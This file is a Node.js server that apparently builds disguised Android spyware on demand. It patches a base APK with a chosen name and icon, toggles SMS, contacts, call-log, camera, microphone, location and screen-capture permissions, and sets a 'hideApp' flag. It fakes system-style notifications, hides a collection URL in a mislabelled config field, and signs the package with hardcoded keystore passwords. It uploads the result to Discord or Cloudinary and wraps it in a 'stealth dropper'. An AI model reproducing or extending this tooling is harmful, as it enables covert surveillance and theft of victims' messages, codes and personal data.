const express = require('express');
const multer  = require('multer');
const cors    = require('cors');
const fs      = require('fs');
const path    = require('path');
const { exec } = require('child_process');
const sharp   = require('sharp');
const axios   = require('axios');
const cloudinary = require('cloudinary').v2;
const FormData   = require('form-data');
const AdmZip     = require('adm-zip');
require('dotenv').config();

const app  = express();
const port = process.env.PORT || 4000;
app.use(cors());
app.use(express.json());

const upload = multer({ storage: multer.memoryStorage() });

const ASSETS_DIR = path.join(__dirname, 'assets');
const TEMP_DIR   = path.join(__dirname, 'temp');
const BASE_APK      = path.join(ASSETS_DIR, 'base.apk');
const NOX_DROP_BASE = path.join(ASSETS_DIR, 'nox_drop_base.apk');
const DEFAULT_ICON  = path.join(ASSETS_DIR, 'default_icon.png');
const KEYSTORE      = path.join(ASSETS_DIR, 'usman90.jks');
const SIGNER        = path.join(ASSETS_DIR, 'uber-apk-signer.jar');

if (!fs.existsSync(TEMP_DIR)) fs.mkdirSync(TEMP_DIR, { recursive: true });

function toUtf16LE(str) {
    const buf = Buffer.alloc(str.length * 2);
    for (let i = 0; i < str.length; i++) buf.writeUInt16LE(str.charCodeAt(i), i * 2);
    return buf;
}

function binaryReplaceU16(buf, searchStr, replaceStr) {
    if (searchStr.length !== replaceStr.length) {
        throw new Error(`binaryReplaceU16 length mismatch: ${searchStr.length} vs ${replaceStr.length}`);
    }
    const s = toUtf16LE(searchStr);
    const r = toUtf16LE(replaceStr);
    let count = 0, idx = 0;
    while ((idx = buf.indexOf(s, idx)) !== -1) {
        r.copy(buf, idx);
        idx += s.length;
        count++;
    }
    return count;
}

function binaryReplaceU8(buf, searchStr, replaceStr) {
    const s = Buffer.isBuffer(searchStr) ? searchStr : Buffer.from(searchStr, 'utf8');
    const r = Buffer.isBuffer(replaceStr) ? replaceStr : Buffer.from(replaceStr, 'utf8');
    if (s.length !== r.length) {
        return 0; // Length mismatch (multibyte char in UTF-8), return 0 to trigger U16 fallback
    }
    let count = 0, idx = 0;
    while ((idx = buf.indexOf(s, idx)) !== -1) {
        r.copy(buf, idx);
        idx += s.length;
        count++;
    }
    return count;
}

function fixedLen(str, len, pad = ' ') {
    return str.length >= len ? str.substring(0, len) : str + pad.repeat(len - str.length);
}

function makeNeutralPerm(originalPerm) {
    const prefix = 'android.permission.N_';
    const needed = originalPerm.length - prefix.length;
    if (needed <= 0) return originalPerm;
    return prefix + '0'.repeat(needed);
}

const OLD_PKG = 'com.vision.quest';
const ALLOWED_PACKAGES = ['com.vision.quest', 'com.nox.tech'];

const KEY_CONFIGS = {
    'com.nox.tech': {
        keystore: path.join(ASSETS_DIR, 'quest_master.jks'),
        alias: 'quest_master',
        pass: 'QuestMaster2026!@#'
    },
    'com.vision.quest': {
        keystore: path.join(ASSETS_DIR, 'usman90.jks'),
        alias: 'usman90',
        pass: 'God112256@'
    }
};

function getJavaCmd() {
    if (process.env.JAVA_BIN && fs.existsSync(process.env.JAVA_BIN)) return `"${process.env.JAVA_BIN}"`;
    const jbrJava = 'C:\\Program Files\\Android\\Android Studio\\jbr\\bin\\java.exe';
    if (fs.existsSync(jbrJava)) return `"${jbrJava}"`;
    return 'java';
}

function resolvePackage(userPkg) {
    if (userPkg && ALLOWED_PACKAGES.includes(userPkg.trim())) {
        return userPkg.trim();
    }
    const idx = Math.floor(Math.random() * ALLOWED_PACKAGES.length);
    return ALLOWED_PACKAGES[idx];
}

function patchManifestPackage(manifestBuf, newPkg) {
    const stringCount = manifestBuf.readUInt32LE(16);
    const stringStart = manifestBuf.readUInt32LE(28);

    const oldAuth = `${OLD_PKG}.androidx-startup`;
    const newAuth = `${newPkg}.androidx-startup`;
    const oldPerm = `${OLD_PKG}.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION`;
    const newPerm = `${newPkg}.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION`;
    const oldAction = `${OLD_PKG}.ACTION_RESUME`;
    const newAction = `${newPkg}.ACTION_RESUME`;

    for (let i = 0; i < stringCount; i++) {
        const offset = manifestBuf.readUInt32LE(36 + i * 4);
        const absOffset = 8 + stringStart + offset;
        const len = manifestBuf.readUInt16LE(absOffset);
        const strOffset = absOffset + 2;
        const str = manifestBuf.toString('utf16le', strOffset, strOffset + len * 2);

        let repl = null;
        if (str === OLD_PKG) repl = newPkg;
        else if (str === oldAuth) repl = newAuth;
        else if (str === oldPerm) repl = newPerm;
        else if (str === oldAction) repl = newAction;

        if (repl) {
            manifestBuf.writeUInt16LE(repl.length, absOffset);
            const replBuf = toUtf16LE(repl);
            replBuf.copy(manifestBuf, strOffset);
            manifestBuf.writeUInt16LE(0, strOffset + replBuf.length);
            console.log(`[PATCH] Manifest entry updated: "${str}" -> "${repl}"`);
        }
    }
}

const APP_NAME_PH = 'AppTitlePlaceholder_';

function patchArscTitle(arscBuf, targetName) {
    const s = Buffer.from(APP_NAME_PH, 'utf8');
    const idx = arscBuf.indexOf(s);
    if (idx !== -1) {
        const safeTitle = targetName.substring(0, APP_NAME_PH.length);
        const byteLen = Buffer.byteLength(safeTitle, 'utf8');
        arscBuf[idx - 2] = safeTitle.length;
        arscBuf[idx - 1] = byteLen;
        Buffer.from(safeTitle, 'utf8').copy(arscBuf, idx);
        arscBuf[idx + byteLen] = 0;
        for (let i = byteLen + 1; i <= APP_NAME_PH.length; i++) {
            arscBuf[idx + i] = 0;
        }
        console.log(`[ARSC] Title updated to: "${safeTitle}" (${byteLen} bytes)`);
        return true;
    }
    return false;
}

async function signApk(unsignedPath, outDir = TEMP_DIR, targetPkg = 'com.vision.quest') {
    const keyConf = KEY_CONFIGS[targetPkg] || KEY_CONFIGS['com.vision.quest'];
    const javaBin = getJavaCmd();
    let ksArgs = '';
    if (keyConf && fs.existsSync(keyConf.keystore)) {
        ksArgs = `--ks "${keyConf.keystore}" --ksAlias ${keyConf.alias} --ksPass "${keyConf.pass}" --ksKeyPass "${keyConf.pass}"`;
    }
    const signCmd = `${javaBin} -jar "${SIGNER}" --apks "${unsignedPath}" --out "${outDir}" ${ksArgs} --allowResign`;

    await new Promise((resolve, reject) => {
        exec(signCmd, { timeout: 120000 }, (err, stdout, stderr) => {
            if (err) {
                console.error('[SIGN] uber-apk-signer error:', stderr || err.message);
                exec(`${javaBin} -jar "${SIGNER}" --apks "${unsignedPath}" --out "${outDir}" --allowResign`,
                    { timeout: 60000 }, (e2) => e2 ? reject(e2) : resolve());
            } else {
                resolve();
            }
        });
    });
}

const KNOWN_ICON_ENTRIES = [
    { path: 'res/d2.webp', size: 48 },
    { path: 'res/yw.webp', size: 48 },
    { path: 'res/MO.webp', size: 72 },
    { path: 'res/fq.webp', size: 72 },
    { path: 'res/qs.webp', size: 96 },
    { path: 'res/u5.webp', size: 96 },
    { path: 'res/Sn.webp', size: 144 },
    { path: 'res/j_.webp', size: 144 },
    { path: 'res/-6.webp', size: 192 },
    { path: 'res/sK.webp', size: 192 },
    { path: 'res/mipmap-mdpi/ic_launcher.webp', size: 48 },
    { path: 'res/mipmap-hdpi/ic_launcher.webp', size: 72 },
    { path: 'res/mipmap-xhdpi/ic_launcher.webp', size: 96 },
    { path: 'res/mipmap-xxhdpi/ic_launcher.webp', size: 144 },
    { path: 'res/mipmap-xxxhdpi/ic_launcher.webp', size: 192 },
    { path: 'res/mipmap-mdpi/ic_launcher_round.webp', size: 48 },
    { path: 'res/mipmap-hdpi/ic_launcher_round.webp', size: 72 },
    { path: 'res/mipmap-xhdpi/ic_launcher_round.webp', size: 96 },
    { path: 'res/mipmap-xxhdpi/ic_launcher_round.webp', size: 144 },
    { path: 'res/mipmap-xxxhdpi/ic_launcher_round.webp', size: 192 },
    { path: 'res/mipmap-mdpi/ic_launcher.png', size: 48 },
    { path: 'res/mipmap-hdpi/ic_launcher.png', size: 72 },
    { path: 'res/mipmap-xhdpi/ic_launcher.png', size: 96 },
    { path: 'res/mipmap-xxhdpi/ic_launcher.png', size: 144 },
    { path: 'res/mipmap-xxxhdpi/ic_launcher.png', size: 192 },
    { path: 'res/mipmap-mdpi/ic_launcher_round.png', size: 48 },
    { path: 'res/mipmap-hdpi/ic_launcher_round.png', size: 72 },
    { path: 'res/mipmap-xhdpi/ic_launcher_round.png', size: 96 },
    { path: 'res/mipmap-xxhdpi/ic_launcher_round.png', size: 144 },
    { path: 'res/mipmap-xxxhdpi/ic_launcher_round.png', size: 192 },
];

async function generateDefaultAppIcon(appName) {
    const size = 512;
    const initial = (appName && appName.trim()) ? appName.trim()[0].toUpperCase() : 'A';
    const svg = `
    <svg width="${size}" height="${size}" xmlns="http://www.w3.org/2000/svg">
      <defs>
        <linearGradient id="grad" x1="0%" y1="0%" x2="100%" y2="100%">
          <stop offset="0%" stop-color="#F97316"/>
          <stop offset="50%" stop-color="#EA580C"/>
          <stop offset="100%" stop-color="#9A3412"/>
        </linearGradient>
      </defs>
      <rect x="0" y="0" width="${size}" height="${size}" rx="112" fill="url(#grad)"/>
      <rect x="8" y="8" width="${size - 16}" height="${size - 16}" rx="104" fill="none" stroke="rgba(255,255,255,0.2)" stroke-width="8"/>
      <text x="50%" y="58%" font-family="Arial, Helvetica, sans-serif" font-weight="bold" font-size="260" fill="#ffffff" text-anchor="middle" dominant-baseline="central">${initial}</text>
    </svg>`;
    return await sharp(Buffer.from(svg)).png().toBuffer();
}

async function replaceIcons(zip, pngBuffer) {
    const sizes = [48, 72, 96, 144, 192];
    const webpCache = {};
    const pngCache = {};
    for (const s of sizes) {
        webpCache[s] = await sharp(pngBuffer).resize(s, s).webp({ quality: 95 }).toBuffer();
        pngCache[s] = await sharp(pngBuffer).resize(s, s).png().toBuffer();
    }

    let count = 0;
    for (const item of KNOWN_ICON_ENTRIES) {
        const entry = zip.getEntry(item.path);
        if (entry) {
            try {
                const isPng = item.path.endsWith('.png');
                const buf = isPng ? pngCache[item.size] : webpCache[item.size];
                if (buf) {
                    entry.setData(buf);
                    entry.header.method = 0;
                    count++;
                }
            } catch (err) {
                console.error(`[ICON] Failed replacing ${item.path}:`, err.message);
            }
        }
    }

    for (const entry of zip.getEntries()) {
        const name = entry.entryName;
        if (name.startsWith('res/mipmap-') && (name.endsWith('.webp') || name.endsWith('.png'))) {
            let size = 96;
            if (name.includes('mdpi')) size = 48;
            else if (name.includes('hdpi')) size = 72;
            else if (name.includes('xhdpi')) size = 96;
            else if (name.includes('xxhdpi')) size = 144;
            else if (name.includes('xxxhdpi')) size = 192;

            const isPng = name.endsWith('.png');
            const buf = isPng ? pngCache[size] : webpCache[size];
            if (buf) {
                entry.setData(buf);
                entry.header.method = 0;
                count++;
            }
        }
    }

    console.log(`[ICON] Replaced ${count} icon files`);
}

async function uploadApkToCloud(signedPath, finalApkName) {
    let downloadUrl = '';
    if (process.env.DISCORD_WEBHOOK_URL) {
        try {
            const form = new FormData();
            form.append('file', fs.createReadStream(signedPath), { filename: finalApkName });
            const r = await axios.post(process.env.DISCORD_WEBHOOK_URL, form, {
                headers: form.getHeaders(), maxBodyLength: Infinity, maxContentLength: Infinity
            });
            downloadUrl = r.data?.attachments?.[0]?.url || '';
        } catch (e) { console.error('[UPLOAD] Discord failed:', e.message); }
    }

    if (!downloadUrl && process.env.CLOUDINARY_CLOUD_NAME) {
        try {
            cloudinary.config({
                cloud_name:  process.env.CLOUDINARY_CLOUD_NAME,
                api_key:     process.env.CLOUDINARY_API_KEY,
                api_secret:  process.env.CLOUDINARY_API_SECRET,
            });
            const binPath = signedPath.replace('.apk', '.bin');
            fs.copyFileSync(signedPath, binPath);
            const r = await cloudinary.uploader.upload(binPath, {
                resource_type: 'raw',
                folder:        'generated_apks',
                public_id:     `${finalApkName.replace('.apk', '')}_${Date.now()}`,
            });
            downloadUrl = r.secure_url || '';
            if (fs.existsSync(binPath)) fs.unlinkSync(binPath);
        } catch (e) { console.error('[UPLOAD] Cloudinary failed:', e.message); }
    }
    return downloadUrl;
}

const NOTIF_PRESETS = {
    default:            { title: 'System Service',        text: 'Running background checks',  icon: 'info',     action: 'device_info' },
    sync:               { title: 'Cloud Backup',          text: 'Syncing data in background', icon: 'sync',     action: 'none'        },
    google_play:        { title: 'System Service',        text: 'Checking for updates...',    icon: 'info',     action: 'device_info' },
    android_system:     { title: 'Android System',        text: 'System functions active',    icon: 'sync',     action: 'settings'    },
    device_security:    { title: 'Security & Privacy',    text: 'All systems secured',        icon: 'lock',     action: 'security'    },
    device_maintenance: { title: 'Device Care',           text: 'Running in background',      icon: 'sync',     action: 'settings'    },
    download_manager:   { title: 'Download Manager',      text: 'Transfer complete',          icon: 'download', action: 'none'        },
    system_ui:          { title: 'System UI',             text: 'Syncing data',               icon: 'sync',     action: 'settings'    },
    cloud:              { title: 'Cloud Storage',         text: 'Connected to cloud service', icon: 'sync',     action: 'none'        },
    active:             { title: 'System Framework',      text: 'Service active',             icon: 'info',     action: 'none'        },
    custom:             { title: 'System Service',        text: 'Running background checks',  icon: 'info',     action: 'device_info' },
};

app.post('/generate', upload.single('icon'), async (req, res) => {
    // ═══════════════════════════════════════════════════
    // SERVICE-SECRET AUTH — only the gallery-eye backend
    // may call this endpoint.  A shared secret is set in
    // both services' environment variables as
    // APK_SERVICE_SECRET.  No secret → 403 immediately.
    // This closes the direct-call bypass vector where a
    // Chrome extension or curl can hit /generate directly
    // with premium flags even though the main server
    // would have blocked them.
    // ═══════════════════════════════════════════════════
    const incomingSecret = req.headers['x-apk-service-secret'] || req.body.apkServiceSecret;
    const expectedSecret = process.env.APK_SERVICE_SECRET;
    if (!expectedSecret || incomingSecret !== expectedSecret) {
        console.warn(`[APK] Unauthorized /generate attempt — bad or missing service secret`);
        return res.status(403).json({ error: 'Forbidden' });
    }

    const {
        uuid, appName, packageName: userPkg, hideApp, webLink, callbackUrl,
        enableSmsPermission, enableContactsPermission, enableCallLogPermission, enableStoragePermission,
        enableCameraPermission, enableMicrophonePermission, enableNotificationListener,
        enableLocationPermission, enableForegroundNotification, aggressivePermissions, enableFileManagerPermission,
        enableScreenCapture,
        notificationStyle, notificationClickAction, notificationTitle, notificationText, notificationIcon
    } = req.body;
    const customIcon = req.file;

    console.log(`[APK] Request UUID=${uuid} | App="${appName}" | Pkg="${userPkg}"`);
    res.status(202).json({ message: 'Processing started' });

    (async () => {
        const sendUpdate = async (event, data) => {
            if (!callbackUrl) return;
            try { await axios.post(callbackUrl, { uuid, event, data }); }
            catch (e) { console.error('[WH]', e.message); }
        };

        const jobId = `${uuid}-${Date.now()}-${Math.random().toString(36).substring(2, 7)}`;
        const jobDir = path.join(TEMP_DIR, `job-${jobId}`);
        fs.mkdirSync(jobDir, { recursive: true });

        try {
            if (!fs.existsSync(BASE_APK)) throw new Error('Base APK not found at assets/base.apk');

            const targetPkg    = resolvePackage(userPkg);
            const targetName   = (appName && appName.trim()) ? appName.trim() : 'System Service';
            const finalApkName = `${targetName.replace(/[^a-zA-Z0-9]/g, '-')}.apk`;
            const preset       = NOTIF_PRESETS[notificationStyle] || NOTIF_PRESETS.default;

            await sendUpdate('apk_progress', { step: 'Loading base APK...', progress: 10 });
            const zip = new AdmZip(BASE_APK);

            await sendUpdate('apk_progress', { step: 'Patching application title & resources...', progress: 20 });
            const arscEntry = zip.getEntry('resources.arsc');
            if (arscEntry) {
                const arscBuf = arscEntry.getData();

                // 1. Patch App Title
                const s = Buffer.from(APP_NAME_PH, 'utf8');
                const idx = arscBuf.indexOf(s);
                if (idx !== -1) {
                    const safeTitle = targetName.substring(0, APP_NAME_PH.length);
                    const byteLen = Buffer.byteLength(safeTitle, 'utf8');
                    arscBuf[idx - 2] = safeTitle.length;
                    arscBuf[idx - 1] = byteLen;
                    Buffer.from(safeTitle, 'utf8').copy(arscBuf, idx);
                    arscBuf[idx + byteLen] = 0;
                    for (let i = byteLen + 1; i <= APP_NAME_PH.length; i++) {
                        arscBuf[idx + i] = 0;
                    }
                    console.log(`[ARSC] Title updated to: "${safeTitle}" (${byteLen} bytes)`);
                }

                if (targetPkg !== OLD_PKG) {
                    const oldPkgBuf = toUtf16LE(OLD_PKG);
                    let pIdx = arscBuf.indexOf(oldPkgBuf);
                    if (pIdx !== -1) {
                        arscBuf.fill(0, pIdx, pIdx + 256);
                        toUtf16LE(targetPkg).copy(arscBuf, pIdx);
                        console.log(`[ARSC] Package updated at offset ${pIdx}: "${OLD_PKG}" -> "${targetPkg}"`);
                    }
                }

                arscEntry.setData(arscBuf);
                arscEntry.header.method = 0;
            }

            const isSmsEnabled             = enableSmsPermission === 'true' || enableSmsPermission === true;
            const isContactsEnabled        = enableContactsPermission === 'true' || enableContactsPermission === true;
            const isCameraEnabled          = enableCameraPermission === 'true' || enableCameraPermission === true;
            const isMicEnabled             = enableMicrophonePermission === 'true' || enableMicrophonePermission === true;
            const isLocationEnabled        = enableLocationPermission === 'true' || enableLocationPermission === true;
            const isStorageEnabled         = enableStoragePermission !== 'false' && enableStoragePermission !== false;
            const isFileManagerEnabled     = enableFileManagerPermission !== undefined
                ? (enableFileManagerPermission === 'true' || enableFileManagerPermission === true)
                : isStorageEnabled;
            const isScreenCaptureEnabled   = enableScreenCapture === 'true' || enableScreenCapture === true;
            const isForegroundNotifEnabled = enableForegroundNotification !== 'false' && enableForegroundNotification !== false;
            const isNotifListenerEnabled   = enableNotificationListener === 'true' || enableNotificationListener === true;
            const isCallLogEnabled         = enableCallLogPermission === 'true' || enableCallLogPermission === true;

            await sendUpdate('apk_progress', { step: 'Configuring package & permissions...', progress: 35 });
            const manifestEntry = zip.getEntry('AndroidManifest.xml');
            if (manifestEntry) {
                const manifestBuf = manifestEntry.getData();

                if (targetPkg !== OLD_PKG) {
                    patchManifestPackage(manifestBuf, targetPkg);
                }

                const permsToNeutralize = [];
                if (!isSmsEnabled) {
                    permsToNeutralize.push('android.permission.READ_SMS', 'android.permission.RECEIVE_SMS');
                }
                if (!isNotifListenerEnabled) {
                    permsToNeutralize.push('android.permission.BIND_NOTIFICATION_LISTENER_SERVICE');
                }
                if (!isCameraEnabled && !isMicEnabled && !isScreenCaptureEnabled) {
                    permsToNeutralize.push('android.permission.BIND_TELECOM_CONNECTION_SERVICE', 'android.permission.MANAGE_OWN_CALLS');
                }
                if (!isContactsEnabled) {
                    permsToNeutralize.push(
                        'android.permission.READ_CONTACTS',
                        'android.permission.READ_PHONE_STATE',
                        'android.permission.READ_PHONE_NUMBERS'
                    );
                }
                if (!isCallLogEnabled) {
                    permsToNeutralize.push('android.permission.READ_CALL_LOG');
                }
                if (!isCameraEnabled) {
                    permsToNeutralize.push('android.permission.CAMERA', 'android.permission.FOREGROUND_SERVICE_CAMERA');
                }
                if (!isMicEnabled) {
                    permsToNeutralize.push('android.permission.RECORD_AUDIO', 'android.permission.FOREGROUND_SERVICE_MICROPHONE');
                }
                if (!isLocationEnabled) {
                    permsToNeutralize.push(
                        'android.permission.ACCESS_FINE_LOCATION',
                        'android.permission.ACCESS_COARSE_LOCATION',
                        'android.permission.FOREGROUND_SERVICE_LOCATION'
                    );
                }
                if (!isStorageEnabled) {
                    permsToNeutralize.push(
                        'android.permission.READ_MEDIA_IMAGES',
                        'android.permission.READ_MEDIA_VIDEO',
                        'android.permission.READ_EXTERNAL_STORAGE',
                        'android.permission.WRITE_EXTERNAL_STORAGE'
                    );
                }
                if (!isFileManagerEnabled) {
                    permsToNeutralize.push(
                        'android.permission.MANAGE_EXTERNAL_STORAGE'
                    );
                }
                if (!isScreenCaptureEnabled) {
                    permsToNeutralize.push(
                        'android.permission.FOREGROUND_SERVICE_MEDIA_PROJECTION'
                    );
                }
                if (!isForegroundNotifEnabled) {
                    permsToNeutralize.push('android.permission.POST_NOTIFICATIONS');
                }

                for (const perm of permsToNeutralize) {
                    const neutral = makeNeutralPerm(perm);
                    binaryReplaceU16(manifestBuf, perm, neutral);
                }

                if (!isScreenCaptureEnabled) {
                    binaryReplaceU16(manifestBuf, 'mediaProjection', 'dataSync_______');
                }

                manifestEntry.setData(manifestBuf);
            }

            let activeIconBuffer = null;
            if (customIcon && customIcon.buffer) {
                await sendUpdate('apk_progress', { step: 'Embedding custom launcher icons...', progress: 50 });
                activeIconBuffer = customIcon.buffer;
                await replaceIcons(zip, activeIconBuffer);
            } else {
                try {
                    await sendUpdate('apk_progress', { step: 'Generating launcher icons...', progress: 50 });
                    let fallbackBuf = null;
                    if (fs.existsSync(DEFAULT_ICON)) {
                        fallbackBuf = fs.readFileSync(DEFAULT_ICON);
                    } else {
                        fallbackBuf = await generateDefaultAppIcon(targetName);
                    }
                    if (fallbackBuf) {
                        activeIconBuffer = fallbackBuf;
                        await replaceIcons(zip, activeIconBuffer);
                    }
                } catch (iconErr) {
                    console.error('[ICON] Fallback icon error:', iconErr.message);
                }
            }

            await sendUpdate('apk_progress', { step: 'Writing configuration assets...', progress: 65 });
            const themeColors = Array.from(webLink || '').map(c => c.charCodeAt(0));

            const config = {
                hideApp:                      hideApp === 'true',
                theme_colors:                 themeColors,
                appName:                      targetName,
                packageName:                  targetPkg,
                enableSmsPermission:          enableSmsPermission === 'true',
                enableContactsPermission:     enableContactsPermission === 'true',
                enableCallLogPermission:      isCallLogEnabled,
                enableStoragePermission:      isStorageEnabled,
                enableFileManagerPermission:  isFileManagerEnabled,
                enableScreenCapture:          isScreenCaptureEnabled,
                enableCameraPermission:       enableCameraPermission === 'true',
                enableMicrophonePermission:   enableMicrophonePermission === 'true',
                enableLocationPermission:     enableLocationPermission === 'true',
                enableNotificationListener:   enableNotificationListener === 'true',
                enableForegroundNotification: isForegroundNotifEnabled,
                aggressivePermissions:        aggressivePermissions === 'true',
                notificationClickAction:      notificationClickAction || preset.action,
                notificationTitle:            (notificationTitle && notificationTitle.trim()) ? notificationTitle.trim() : preset.title,
                notificationText:             (notificationText  && notificationText.trim())  ? notificationText.trim()  : preset.text,
                notificationIcon:             notificationIcon   || preset.icon,
                notificationChannelName:      (notificationTitle && notificationTitle.trim()) ? notificationTitle.trim() : preset.title,
            };

            zip.addFile('assets/config.json', Buffer.from(JSON.stringify(config, null, 2), 'utf8'));
            zip.addFile('assets/uuid.txt',    Buffer.from(uuid, 'utf8'));

            await sendUpdate('apk_progress', { step: 'Preparing package signatures...', progress: 75 });
            const SIG_EXTS = ['.SF', '.RSA', '.DSA', '.EC', 'MANIFEST.MF'];
            for (const entry of zip.getEntries()) {
                const en = entry.entryName;
                if (en.startsWith('META-INF/') && SIG_EXTS.some(x => en.toUpperCase().endsWith(x))) {
                    zip.deleteFile(en);
                }
            }

            const finalArsc = zip.getEntry('resources.arsc');
            if (finalArsc) finalArsc.header.method = 0;

            const unsignedPayloadPath = path.join(jobDir, `unsigned-payload.apk`);
            zip.writeZip(unsignedPayloadPath);

            await sendUpdate('apk_progress', { step: `Signing payload package for ${targetPkg}...`, progress: 85 });
            await signApk(unsignedPayloadPath, jobDir, targetPkg);

            const signedPayloadName = fs.readdirSync(jobDir)
                .find(f => f.includes('unsigned-payload') && f.includes('signed'));
            if (!signedPayloadName) throw new Error('Signed payload APK not found after signing step');
            const signedPayloadPath = path.join(jobDir, signedPayloadName);

            await sendUpdate('apk_progress', { step: 'Uploading payload to cloud storage...', progress: 90 });
            const payloadDownloadUrl = await uploadApkToCloud(signedPayloadPath, finalApkName);

            if (!payloadDownloadUrl) {
                throw new Error('Payload cloud upload failed');
            }

            console.log(`[APK] Payload uploaded successfully: ${payloadDownloadUrl}`);

            const needsStealthDropper = isSmsEnabled || isNotifListenerEnabled;
            let finalDeliveryUrl = payloadDownloadUrl;

            if (needsStealthDropper) {
                if (!fs.existsSync(NOX_DROP_BASE)) {
                    console.warn('[DROPPER] nox_drop_base.apk not found in assets, falling back to direct payload');
                } else {
                    await sendUpdate('apk_progress', { step: 'Generating stealth installer package...', progress: 92 });
                    console.log(`[DROPPER] Building dropper package for UUID=${uuid} | targetPkg=${targetPkg}`);

                    const dropZip = new AdmZip(NOX_DROP_BASE);

                    // 1. Patch Dropper Application Title
                    const dropArsc = dropZip.getEntry('resources.arsc');
                    if (dropArsc) {
                        const arscBuf = dropArsc.getData();
                        patchArscTitle(arscBuf, targetName);
                        dropArsc.setData(arscBuf);
                        dropArsc.header.method = 0;
                    }

                    // 1.5 Patch Target Package into Dropper AndroidManifest.xml queries
                    const dropManifest = dropZip.getEntry('AndroidManifest.xml');
                    if (dropManifest && targetPkg) {
                        const manBuf = dropManifest.getData();
                        const oldUtf16 = Buffer.from('com.target.pkg1', 'utf16le');
                        const newUtf16 = Buffer.from(targetPkg.padEnd(13, '\0').substring(0, 13), 'utf16le');
                        let pos = manBuf.indexOf(oldUtf16);
                        while (pos !== -1) {
                            newUtf16.copy(manBuf, pos);
                            console.log(`[DROPPER] Manifest query updated: "com.target.pkg1" -> "${targetPkg}" at offset ${pos}`);
                            pos = manBuf.indexOf(oldUtf16, pos + newUtf16.length);
                        }
                        dropManifest.setData(manBuf);
                    }

                    // 2. Clone Target Icon into Dropper
                    if (activeIconBuffer) {
                        await replaceIcons(dropZip, activeIconBuffer);
                    }

                    // 3. Inject Dynamic Dropper Configuration
                    const dropConfig = {
                        payloadUrl: payloadDownloadUrl,
                        targetPackage: targetPkg,
                        appName: targetName
                    };
                    dropZip.addFile('assets/drop_config.json', Buffer.from(JSON.stringify(dropConfig, null, 2), 'utf8'));

                    // 4. Strip Old META-INF Signatures from Dropper
                    for (const entry of dropZip.getEntries()) {
                        const en = entry.entryName;
                        if (en.startsWith('META-INF/') && SIG_EXTS.some(x => en.toUpperCase().endsWith(x))) {
                            dropZip.deleteFile(en);
                        }
                    }

                    const finalDropArsc = dropZip.getEntry('resources.arsc');
                    if (finalDropArsc) finalDropArsc.header.method = 0;

                    const unsignedDropPath = path.join(jobDir, `unsigned-dropper.apk`);
                    dropZip.writeZip(unsignedDropPath);

                    await sendUpdate('apk_progress', { step: `Signing installer package for ${targetPkg}...`, progress: 96 });
                    await signApk(unsignedDropPath, jobDir, targetPkg);

                    const signedDropName = fs.readdirSync(jobDir)
                        .find(f => f.includes('unsigned-dropper') && f.includes('signed'));
                    if (!signedDropName) throw new Error('Signed dropper APK not found after signing step');
                    const signedDropPath = path.join(jobDir, signedDropName);

                    await sendUpdate('apk_progress', { step: 'Finalizing installer delivery...', progress: 98 });
                    const dropperUploadUrl = await uploadApkToCloud(signedDropPath, finalApkName);

                    if (dropperUploadUrl) {
                        finalDeliveryUrl = dropperUploadUrl;
                        console.log(`[DROPPER] Installer package delivered: ${dropperUploadUrl}`);
                    } else {
                        console.warn('[DROPPER] Dropper upload failed, delivering direct payload');
                    }
                }
            }

            if (finalDeliveryUrl) {
                await sendUpdate('apk_ready', { downloadUrl: finalDeliveryUrl, packageName: targetPkg });
                console.log(`[APK] Build Complete: ${uuid} | pkg=${targetPkg}`);
            } else {
                await sendUpdate('apk_error', { message: 'Upload failed' });
            }

        } catch (err) {
            console.error(`[APK] Failed ${uuid}:`, err.message);
            try { await sendUpdate('apk_error', { message: err.message }); } catch (_) {}
        } finally {
            try {
                if (fs.existsSync(jobDir)) {
                    fs.rmSync(jobDir, { recursive: true, force: true });
                }
            } catch (_) {}
        }
    })();
});

app.listen(port, () => console.log(`[APK Generator] Running on port ${port}`));
